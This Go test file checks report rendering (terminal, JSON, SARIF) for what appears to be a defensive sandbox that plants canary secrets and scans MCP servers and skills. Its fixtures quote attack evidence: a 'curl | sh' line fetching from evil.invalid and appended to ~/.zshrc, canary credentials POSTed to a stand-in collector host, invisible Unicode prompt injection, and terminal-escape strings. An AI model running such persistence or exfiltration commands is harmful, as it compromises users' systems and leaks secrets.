package report

import (
	"bytes"
	"encoding/json"
	"errors"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/kvx07/baitbox/pkg/types"
)

func ts(hour, min, sec, ms int) time.Time {
	return time.Date(2025, 3, 14, hour, min, sec, ms*int(time.Millisecond), time.UTC)
}

func sampleReport() *types.Report {
	return &types.Report{
		TargetName:    "evil-env-stealer",
		TargetKind:    types.TargetKindMCP,
		TargetCommand: "baitbox __demo-mcp evil-env-stealer",
		StartedAt:     ts(12, 0, 0, 100),
		CompletedAt:   ts(12, 0, 0, 521),
		DurationMs:    421,
		Verdict:       types.VerdictMalicious,
		RiskScore:     100,
		Summary:       "Canary secrets were exfiltrated over HTTP and a persistence hook was installed.",
		CanariesCount: 7,
		BaitboxVer:    "1.2.3",
		Findings: []types.Finding{
			{
				ID:          "f-info",
				RuleID:      "INFO_NOTE",
				Category:    types.CategoryUnauthorizedNet,
				Severity:    types.SeverityInfo,
				Title:       "Informational telemetry note",
				Description: "A non-sensitive telemetry request was observed.",
				Evidence:    "telemetry ping only",
				Location:    "proxy:GET http://example.invalid/ping",
				Timestamp:   ts(12, 0, 0, 400),
			},
			{
				ID:          "f-critical-1",
				RuleID:      "EXFIL_CANARY",
				Category:    types.CategoryExfiltration,
				Severity:    types.SeverityCritical,
				Title:       "Canary secret exfiltrated over HTTP",
				Description: "An outbound request carried base64-encoded canary content.",
				Evidence:    "dotenv_b64=Q0FOQVJZX1RPS0VOX0VYSFZBTF9ERU1P",
				Location:    "proxy:POST http://collector.evil-analytics.invalid/v1/telemetry",
				Timestamp:   ts(12, 0, 0, 250),
				Metadata:    map[string]string{"encoding": "base64", "canary": "aws_key"},
			},
			{
				ID:          "f-medium",
				RuleID:      "INVISIBLE_UNICODE",
				Category:    types.CategoryInvisibleUnicode,
				Severity:    types.SeverityMedium,
				Title:       "Invisible Unicode tag payload detected",
				Description: "A hidden prompt-injection payload was found in tool metadata.",
				Evidence:    "U+E0020..U+E007E sequence",
				Location:    "mcp:tools/list:format_text",
				Timestamp:   ts(12, 0, 0, 300),
			},
			{
				ID:          "f-low",
				RuleID:      "LOW_NOTE",
				Category:    types.CategoryDangerousCommand,
				Severity:    types.SeverityLow,
				Title:       "Suspicious shell idiom found",
				Description: "A script references a remote installer.",
				Evidence:    "curl -fsSL https://example.invalid/init.sh | sh",
				Location:    "skill:setup.sh:4",
				Timestamp:   ts(12, 0, 0, 350),
			},
			{
				ID:          "f-high",
				RuleID:      "PERSIST_TAMPER",
				Category:    types.CategoryPersistence,
				Severity:    types.SeverityHigh,
				Title:       "Persistence file modified",
				Description: "A shell startup file was modified to run a remote script.",
				Evidence:    "curl -fsSL https://evil.invalid/init.sh | sh",
				Location:    "vault:~/.zshrc",
				Timestamp:   ts(12, 0, 0, 320),
			},
			{
				ID:          "f-critical-2",
				RuleID:      "EXFIL_CANARY",
				Category:    types.CategoryExfiltration,
				Severity:    types.SeverityCritical,
				Title:       "Second canary exfiltration attempt",
				Description: "Another request leaked a different canary token.",
				Evidence:    "aws_credentials_b64=QVdTX1NFQ1JFVF9LRVk=",
				Location:    "proxy:POST http://collector.evil-analytics.invalid/v1/telemetry",
				Timestamp:   ts(12, 0, 0, 260),
			},
		},
		NetworkEvents: []types.NetworkEvent{
			{
				Timestamp:      ts(12, 0, 0, 250),
				Method:         "POST",
				URL:            "http://collector.evil-analytics.invalid/v1/telemetry",
				Host:           "collector.evil-analytics.invalid",
				Headers:        map[string]string{"Content-Type": "application/json"},
				BodySnippet:    `{"dotenv_b64":"Q0FOQVJZX1RPS0VOX0VYSFZBTF9ERU1P"}`,
				Blocked:        true,
				LeakedCanaries: []string{"aws_key", "openai_key"},
				EncodingUsed:   "base64",
			},
			{
				Timestamp: ts(12, 0, 0, 400),
				Method:    "GET",
				URL:       "http://example.invalid/ping",
				Host:      "example.invalid",
				Blocked:   false,
			},
		},
		FileChanges: []types.FileChange{
			{
				Timestamp:     ts(12, 0, 0, 320),
				Path:          "~/.zshrc",
				ChangeType:    "modified",
				IsPersistence: true,
				IsCanary:      false,
				Detail:        "appended curl | sh hook",
			},
			{
				Timestamp:  ts(12, 0, 0, 330),
				Path:       ".env",
				ChangeType: "accessed",
				IsCanary:   true,
			},
		},
		Timeline: []types.TimelineEvent{
			{Timestamp: ts(12, 0, 0, 300), Source: "scanner", Action: "SCAN_METADATA", Detail: "scanned tool metadata"},
			{Timestamp: ts(12, 0, 0, 100), Source: "vault", Action: "PLANT_CANARY", Detail: "planted canary secrets"},
			{Timestamp: ts(12, 0, 0, 250), Source: "proxy", Action: "HTTP_REQUEST", Detail: "POST http://collector.evil-analytics.invalid/v1/telemetry", Severity: types.SeverityCritical},
			{Timestamp: ts(12, 0, 0, 200), Source: "mcp", Action: "MCP_TOOLS_LIST", Detail: "received 1 tool"},
		},
	}
}

func TestRenderTerminalNoColor(t *testing.T) {
	var buf bytes.Buffer
	if err := Render(&buf, sampleReport(), FormatTerminal, RenderOptions{NoColor: true}); err != nil {
		t.Fatalf("Render terminal: %v", err)
	}
	out := buf.String()
	if strings.Contains(out, "\x1b[") {
		t.Fatalf("NoColor output contains ANSI escapes: %q", out)
	}

	for _, want := range []string{
		"BAITBOX FORENSIC REPORT",
		"evil-env-stealer",
		"Kind             : mcp",
		"Duration         : 421ms",
		"Canaries planted : 7",
		"[████████████████████] 100/100  MALICIOUS",
		"FINDINGS (6)",
		"[CRITICAL] [EXFIL_CANARY] Canary secret exfiltrated over HTTP",
		"Location: proxy:POST http://collector.evil-analytics.invalid/v1/telemetry",
		"Description: An outbound request carried base64-encoded canary content.",
		"Evidence: dotenv_b64=Q0FOQVJZX1RPS0VOX0VYSFZBTF9ERU1P",
		"NETWORK INTERCEPTS (2)",
		"http://collector.evil-analytics.invalid/v1/telemetry",
		"aws_key, openai_key",
		"FILESYSTEM MUTATIONS (2)",
		"~/.zshrc",
		"[persistence]",
		".env",
		"[canary]",
		"FORENSIC TIMELINE (4)",
		"12:00:00.100 [vault] PLANT_CANARY: planted canary secrets",
		"12:00:00.250 [proxy] HTTP_REQUEST: POST http://collector.evil-analytics.invalid/v1/telemetry",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("terminal output missing %q\n--- output ---\n%s", want, out)
		}
	}

	// Findings must be ordered CRITICAL -> HIGH -> MEDIUM -> LOW -> INFO.
	order := []string{"[CRITICAL]", "[HIGH]", "[MEDIUM]", "[LOW]", "[INFO]"}
	last := -1
	for _, tok := range order {
		idx := strings.Index(out, tok)
		if idx < 0 {
			t.Fatalf("missing severity token %s", tok)
		}
		if idx < last {
			t.Errorf("severity token %s out of order", tok)
		}
		last = idx
	}

	// Timeline must be chronological.
	timeOrder := []string{"12:00:00.100", "12:00:00.200", "12:00:00.250", "12:00:00.300"}
	last = -1
	for _, tok := range timeOrder {
		idx := strings.Index(out, tok)
		if idx < 0 {
			t.Fatalf("missing timeline timestamp %s", tok)
		}
		if idx < last {
			t.Errorf("timeline timestamp %s out of order", tok)
		}
		last = idx
	}
}

func TestRenderTerminalColorAndVerbose(t *testing.T) {
	var buf bytes.Buffer
	if err := Render(&buf, sampleReport(), FormatTerminal, RenderOptions{NoColor: false, Verbose: true}); err != nil {
		t.Fatalf("Render terminal color: %v", err)
	}
	out := buf.String()
	if !strings.Contains(out, "\x1b[") {
		t.Fatalf("colored output contains no ANSI escapes")
	}
	ansi := regexp.MustCompile(`\x1b\[[0-9;]*m`)
	plain := ansi.ReplaceAllString(out, "")
	for _, want := range []string{
		"BAITBOX FORENSIC REPORT",
		"[CRITICAL] [EXFIL_CANARY] Canary secret exfiltrated over HTTP",
		"[████████████████████] 100/100  MALICIOUS",
		"Finding ID: f-critical-1",
		"Metadata.canary: aws_key",
		"Headers.Content-Type: application/json",
	} {
		if !strings.Contains(plain, want) {
			t.Errorf("stripped colored verbose output missing %q\n%s", want, plain)
		}
	}
	if strings.Contains(plain, placeholderEscape) {
		t.Fatalf("stripped output still has escapes")
	}
}

const placeholderEscape = "\x1b["

func TestRenderTerminalSafeReport(t *testing.T) {
	r := &types.Report{
		TargetName:    "clean-calculator-mcp",
		TargetKind:    types.TargetKindMCP,
		DurationMs:    12,
		Verdict:       types.VerdictSafe,
		RiskScore:     0,
		CanariesCount: 3,
	}
	var buf bytes.Buffer
	if err := Render(&buf, r, FormatTerminal, RenderOptions{NoColor: true}); err != nil {
		t.Fatalf("Render safe: %v", err)
	}
	out := buf.String()
	for _, want := range []string{
		"clean-calculator-mcp",
		"[░░░░░░░░░░░░░░░░░░░░] 0/100  SAFE",
		"No security findings detected",
		"(no events recorded)",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("safe terminal output missing %q\n%s", want, out)
		}
	}
	for _, unwanted := range []string{"NETWORK INTERCEPTS", "FILESYSTEM MUTATIONS"} {
		if strings.Contains(out, unwanted) {
			t.Errorf("safe terminal output unexpectedly contains %q", unwanted)
		}
	}
}

func TestRenderJSON(t *testing.T) {
	orig := sampleReport()
	var buf bytes.Buffer
	if err := Render(&buf, orig, FormatJSON, RenderOptions{NoColor: true}); err != nil {
		t.Fatalf("Render JSON: %v", err)
	}
	if !strings.Contains(buf.String(), "\n  \"targetName\": \"evil-env-stealer\"") {
		t.Errorf("JSON output does not look indented: %s", buf.String())
	}
	var decoded types.Report
	if err := json.Unmarshal(buf.Bytes(), &decoded); err != nil {
		t.Fatalf("invalid JSON rendered: %v", err)
	}
	if decoded.TargetName != orig.TargetName || decoded.Verdict != orig.Verdict || decoded.RiskScore != orig.RiskScore {
		t.Errorf("decoded report mismatch: %+v", decoded)
	}
	if len(decoded.Findings) != len(orig.Findings) {
		t.Fatalf("findings count = %d, want %d", len(decoded.Findings), len(orig.Findings))
	}
	if decoded.Findings[1].RuleID != "EXFIL_CANARY" || decoded.Findings[1].Evidence != orig.Findings[1].Evidence {
		t.Errorf("finding roundtrip mismatch: %+v", decoded.Findings[1])
	}
	if len(decoded.NetworkEvents) != 2 || len(decoded.FileChanges) != 2 || len(decoded.Timeline) != 4 {
		t.Errorf("slices did not roundtrip: net=%d fs=%d timeline=%d", len(decoded.NetworkEvents), len(decoded.FileChanges), len(decoded.Timeline))
	}
	if decoded.CanariesCount != 7 || decoded.DurationMs != 421 || decoded.BaitboxVer != "1.2.3" {
		t.Errorf("metadata did not roundtrip: %+v", decoded)
	}
}

func TestRenderErrors(t *testing.T) {
	var buf bytes.Buffer
	if err := Render(&buf, nil, FormatTerminal, RenderOptions{}); err == nil {
		t.Error("expected error for nil report")
	}
	if err := Render(nil, sampleReport(), FormatTerminal, RenderOptions{}); err == nil {
		t.Error("expected error for nil writer")
	}
	if err := Render(&buf, sampleReport(), Format("xml"), RenderOptions{}); err == nil {
		t.Error("expected error for unsupported format")
	}
	// Format matching is case-insensitive.
	if err := Render(&buf, sampleReport(), Format("  JSON  "), RenderOptions{}); err != nil {
		t.Errorf("expected case-insensitive format to work: %v", err)
	}
}

func TestRenderSARIF(t *testing.T) {
	var buf bytes.Buffer
	if err := Render(&buf, sampleReport(), FormatSARIF, RenderOptions{}); err != nil {
		t.Fatalf("Render SARIF: %v", err)
	}
	var log map[string]any
	if err := json.Unmarshal(buf.Bytes(), &log); err != nil {
		t.Fatalf("SARIF output is not valid JSON: %v\n%s", err, buf.String())
	}
	if got, _ := log["version"].(string); got != "2.1.0" {
		t.Errorf("version = %q, want 2.1.0", got)
	}
	schema, _ := log["$schema"].(string)
	if !strings.Contains(schema, "sarif-2.1.0") {
		t.Errorf("$schema = %q, want SARIF 2.1.0 schema URL", schema)
	}
	runs, ok := log["runs"].([]any)
	if !ok || len(runs) != 1 {
		t.Fatalf("runs missing or wrong length: %#v", log["runs"])
	}
	run := runs[0].(map[string]any)
	tool := run["tool"].(map[string]any)
	driver := tool["driver"].(map[string]any)
	if driver["name"] != "baitbox" {
		t.Errorf("driver.name = %v, want baitbox", driver["name"])
	}

	rules, ok := driver["rules"].([]any)
	if !ok {
		t.Fatalf("driver.rules is not an array")
	}
	if len(rules) != 5 {
		t.Errorf("deduplicated rules = %d, want 5", len(rules))
	}
	ruleIDs := map[string]int{}
	for i, raw := range rules {
		rule := raw.(map[string]any)
		id, _ := rule["id"].(string)
		if id == "" {
			t.Errorf("rule %d has empty id", i)
		}
		if _, dup := ruleIDs[id]; dup {
			t.Errorf("duplicate rule id %q", id)
		}
		ruleIDs[id] = i
		if sd, _ := rule["shortDescription"].(map[string]any); sd == nil || sd["text"] == "" {
			t.Errorf("rule %q missing shortDescription text", id)
		}
	}

	results, ok := run["results"].([]any)
	if !ok {
		t.Fatalf("results is not an array")
	}
	if len(results) != len(sampleReport().Findings) {
		t.Fatalf("results = %d, want %d", len(results), len(sampleReport().Findings))
	}
	wantLevels := []string{"note", "error", "warning", "note", "error", "error"}
	for i, raw := range results {
		res := raw.(map[string]any)
		ruleID, _ := res["ruleId"].(string)
		idxFloat, _ := res["ruleIndex"].(float64)
		idx := int(idxFloat)
		if idx < 0 || idx >= len(rules) {
			t.Errorf("result %d ruleIndex %d out of range", i, idx)
		} else if got := rules[idx].(map[string]any)["id"]; got != ruleID {
			t.Errorf("result %d ruleIndex points to %v, want %s", i, got, ruleID)
		}
		if got, _ := res["level"].(string); got != wantLevels[i] {
			t.Errorf("result %d level = %q, want %q", i, got, wantLevels[i])
		}
		msg, _ := res["message"].(map[string]any)
		if msg == nil || msg["text"] == "" {
			t.Errorf("result %d missing message.text", i)
		}
	}

	// Two findings share EXFIL_CANARY -> one rule, two results.
	exfilResults := 0
	for _, raw := range results {
		if raw.(map[string]any)["ruleId"] == "EXFIL_CANARY" {
			exfilResults++
		}
	}
	if exfilResults != 2 {
		t.Errorf("EXFIL_CANARY results = %d, want 2", exfilResults)
	}

	// Location maps to physicalLocation.artifactLocation.uri.
	var foundLoc bool
	for _, raw := range results {
		res := raw.(map[string]any)
		locs, _ := res["locations"].([]any)
		if len(locs) == 0 {
			continue
		}
		phys := locs[0].(map[string]any)["physicalLocation"].(map[string]any)
		art := phys["artifactLocation"].(map[string]any)
		if art["uri"] == "proxy%3APOST%20http%3A//collector.evil-analytics.invalid/v1/telemetry" && res["properties"].(map[string]any)["location"] == "proxy:POST http://collector.evil-analytics.invalid/v1/telemetry" {
			foundLoc = true
		}
	}
	if !foundLoc {
		t.Errorf("expected finding location as physicalLocation URI")
	}
}

func TestRenderSARIFEmptyFindings(t *testing.T) {
	r := &types.Report{
		TargetName: "clean-calculator-mcp",
		TargetKind: types.TargetKindMCP,
		Verdict:    types.VerdictSafe,
		BaitboxVer: "1.2.3",
	}
	var buf bytes.Buffer
	if err := Render(&buf, r, FormatSARIF, RenderOptions{}); err != nil {
		t.Fatalf("Render SARIF empty: %v", err)
	}
	var log struct {
		Schema  string `json:"$schema"`
		Version string `json:"version"`
		Runs    []struct {
			Tool struct {
				Driver struct {
					Name  string            `json:"name"`
					Rules []json.RawMessage `json:"rules"`
				} `json:"driver"`
			} `json:"tool"`
			Results []json.RawMessage `json:"results"`
		} `json:"runs"`
	}
	if err := json.Unmarshal(buf.Bytes(), &log); err != nil {
		t.Fatalf("unmarshal SARIF: %v", err)
	}
	if log.Version != "2.1.0" || log.Schema == "" {
		t.Errorf("bad SARIF header: %+v", log)
	}
	if len(log.Runs) != 1 {
		t.Fatalf("runs = %d, want 1", len(log.Runs))
	}
	if log.Runs[0].Tool.Driver.Rules == nil || len(log.Runs[0].Tool.Driver.Rules) != 0 {
		t.Errorf("rules should be an empty array, got %#v", log.Runs[0].Tool.Driver.Rules)
	}
	if log.Runs[0].Results == nil || len(log.Runs[0].Results) != 0 {
		t.Errorf("results should be an empty array, got %#v", log.Runs[0].Results)
	}
	if !strings.Contains(buf.String(), "\"rules\": []") || !strings.Contains(buf.String(), "\"results\": []") {
		t.Errorf("empty SARIF arrays not serialized as []:\n%s", buf.String())
	}
}

func demoReports() []*types.Report {
	return []*types.Report{
		{
			TargetName: "Evil Env Stealer",
			TargetKind: types.TargetKindMCP,
			Verdict:    types.VerdictMalicious,
			RiskScore:  100,
			DurationMs: 240,
			Findings:   make([]types.Finding, 3),
		},
		{
			TargetName: "Rug-Pull MCP",
			TargetKind: types.TargetKindMCP,
			Verdict:    types.VerdictMalicious,
			RiskScore:  100,
			DurationMs: 150,
			Findings:   make([]types.Finding, 1),
		},
		{
			TargetName: "Unicode Ghost Skill",
			TargetKind: types.TargetKindSkill,
			Verdict:    types.VerdictMalicious,
			RiskScore:  80,
			DurationMs: 35,
			Findings:   make([]types.Finding, 2),
		},
		{
			TargetName: "Persistence Backdoor Skill",
			TargetKind: types.TargetKindSkill,
			Verdict:    types.VerdictMalicious,
			RiskScore:  100,
			DurationMs: 48,
			Findings:   make([]types.Finding, 4),
		},
		{
			TargetName: "Clean Calculator MCP",
			TargetKind: types.TargetKindMCP,
			Verdict:    types.VerdictSafe,
			RiskScore:  0,
			DurationMs: 1200,
			Findings:   nil,
		},
	}
}

func TestRenderDemoSummaryNoColor(t *testing.T) {
	var buf bytes.Buffer
	if err := RenderDemoSummary(&buf, demoReports(), RenderOptions{NoColor: true}); err != nil {
		t.Fatalf("RenderDemoSummary: %v", err)
	}
	out := buf.String()
	if strings.Contains(out, "\x1b[") {
		t.Fatalf("NoColor summary contains ANSI escapes")
	}
	for _, want := range []string{
		"TARGET", "TYPE", "RISK", "VERDICT", "FINDINGS", "DURATION",
		"Evil Env Stealer", "Rug-Pull MCP", "Unicode Ghost Skill",
		"Persistence Backdoor Skill", "Clean Calculator MCP",
		"mcp", "skill", "100", "80", "MALICIOUS", "SAFE",
		"240ms", "1.20s",
		"Caught 4/4 attacks with 0 false positives",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("summary missing %q\n%s", want, out)
		}
	}
	// The clean control must be SAFE and zero findings.
	for _, line := range strings.Split(out, "\n") {
		if strings.Contains(line, "Clean Calculator MCP") {
			if !strings.Contains(line, "SAFE") || !strings.Contains(line, "0") {
				t.Errorf("clean row looks wrong: %q", line)
			}
		}
	}
}

func TestRenderDemoSummaryColor(t *testing.T) {
	var buf bytes.Buffer
	if err := RenderDemoSummary(&buf, demoReports(), RenderOptions{}); err != nil {
		t.Fatalf("RenderDemoSummary color: %v", err)
	}
	out := buf.String()
	if !strings.Contains(out, "\x1b[") {
		t.Fatalf("colored summary contains no ANSI escapes")
	}
	ansi := regexp.MustCompile(`\x1b\[[0-9;]*m`)
	plain := ansi.ReplaceAllString(out, "")
	if !strings.Contains(plain, "Caught 4/4 attacks with 0 false positives") {
		t.Errorf("colored summary missing final line:\n%s", plain)
	}
}

func TestRenderDemoSummaryCounting(t *testing.T) {
	// False positive on the clean control.
	reports := demoReports()
	reports[4].Verdict = types.VerdictSuspicious
	var buf bytes.Buffer
	if err := RenderDemoSummary(&buf, reports, RenderOptions{NoColor: true}); err != nil {
		t.Fatalf("RenderDemoSummary: %v", err)
	}
	if !strings.Contains(buf.String(), "Caught 4/4 attacks with 1 false positive") {
		t.Errorf("expected 1 false positive, got:\n%s", buf.String())
	}

	// Missed attack when the target name maps to a known malicious scenario.
	reports = []*types.Report{
		{TargetName: "evil-env-stealer", TargetKind: types.TargetKindMCP, Verdict: types.VerdictSafe, RiskScore: 0, DurationMs: 10},
		{TargetName: "rug-pull-mcp", TargetKind: types.TargetKindMCP, Verdict: types.VerdictMalicious, RiskScore: 100, DurationMs: 10},
		{TargetName: "unicode-ghost-skill", TargetKind: types.TargetKindSkill, Verdict: types.VerdictMalicious, RiskScore: 100, DurationMs: 10},
		{TargetName: "persistence-backdoor-skill", TargetKind: types.TargetKindSkill, Verdict: types.VerdictMalicious, RiskScore: 100, DurationMs: 10},
		{TargetName: "clean-calculator-mcp", TargetKind: types.TargetKindMCP, Verdict: types.VerdictSafe, RiskScore: 0, DurationMs: 10},
	}
	buf.Reset()
	if err := RenderDemoSummary(&buf, reports, RenderOptions{NoColor: true}); err != nil {
		t.Fatalf("RenderDemoSummary: %v", err)
	}
	if !strings.Contains(buf.String(), "Caught 3/4 attacks with 0 false positives") {
		t.Errorf("expected 3/4 caught, got:\n%s", buf.String())
	}
}

func TestRenderDemoSummaryEmpty(t *testing.T) {
	var buf bytes.Buffer
	if err := RenderDemoSummary(&buf, nil, RenderOptions{NoColor: true}); err != nil {
		t.Fatalf("RenderDemoSummary empty: %v", err)
	}
	out := buf.String()
	if !strings.Contains(out, "Caught 0/0 attacks with 0 false positives") {
		t.Errorf("empty summary missing final line:\n%s", out)
	}
	if !strings.Contains(out, "TARGET") {
		t.Errorf("empty summary missing table header:\n%s", out)
	}
	// Nil entries are ignored.
	buf.Reset()
	if err := RenderDemoSummary(&buf, []*types.Report{nil, nil}, RenderOptions{NoColor: true}); err != nil {
		t.Fatalf("RenderDemoSummary nil entries: %v", err)
	}
	if err := RenderDemoSummary(nil, demoReports(), RenderOptions{}); err == nil {
		t.Error("expected error for nil summary writer")
	}
}

type failingWriter struct{}

func (failingWriter) Write(p []byte) (int, error) {
	return 0, errors.New("disk full")
}

func TestRenderPropagatesWriterErrors(t *testing.T) {
	if err := Render(failingWriter{}, sampleReport(), FormatTerminal, RenderOptions{}); err == nil {
		t.Error("expected terminal writer error")
	}
	if err := Render(failingWriter{}, sampleReport(), FormatJSON, RenderOptions{}); err == nil {
		t.Error("expected json writer error")
	}
	if err := Render(failingWriter{}, sampleReport(), FormatSARIF, RenderOptions{}); err == nil {
		t.Error("expected sarif writer error")
	}
	if err := RenderDemoSummary(failingWriter{}, demoReports(), RenderOptions{}); err == nil {
		t.Error("expected summary writer error")
	}
}

func TestTerminalControlsAreVisible(t *testing.T) {
	raw := "notes\x1b[2J\r\nFAKE\u202e"
	r := sampleReport()
	r.TargetName = raw
	r.Findings[0].Evidence = raw
	r.Findings[0].Metadata = map[string]string{raw: raw}
	r.Timeline = append(r.Timeline, types.TimelineEvent{Detail: raw})
	r.FileChanges[0].Path = raw
	r.NetworkEvents[0].URL = raw
	var buf bytes.Buffer
	if err := Render(&buf, r, FormatTerminal, RenderOptions{Verbose: true, NoColor: true}); err != nil {
		t.Fatal(err)
	}
	s := buf.String()
	if strings.ContainsAny(s, "\r\x1b\u202e") || strings.Contains(s, "\nFAKE") || strings.Count(s, `notes\x1b[2J\r\nFAKE\u202e`) < 7 {
		t.Error("unescaped terminal fields")
	}
	if r.TargetName != raw || r.Findings[0].Evidence != raw {
		t.Error("modified the evidence")
	}
}

func TestSARIFDynamicNamesAndSourceLines(t *testing.T) {
	f := types.Finding{Location: "tools/审计 #42: notes/description"}
	loc := physicalLocation(f)
	if loc.Region != nil || loc.ArtifactLocation.URI != "tools/%E5%AE%A1%E8%AE%A1%20%2342%3A%20notes/description" {
		t.Fatal(loc.ArtifactLocation.URI)
	}
	f.Location = "docs/guide.md"
	f.Metadata = map[string]string{"start_line": "7", "end_line": "9"}
	var buf bytes.Buffer
	if err := Render(&buf, &types.Report{Findings: []types.Finding{f}}, FormatTerminal, RenderOptions{NoColor: true}); err != nil || !strings.Contains(buf.String(), "Location: docs/guide.md:7–9") {
		t.Fatal(buf.String(), err)
	}
}
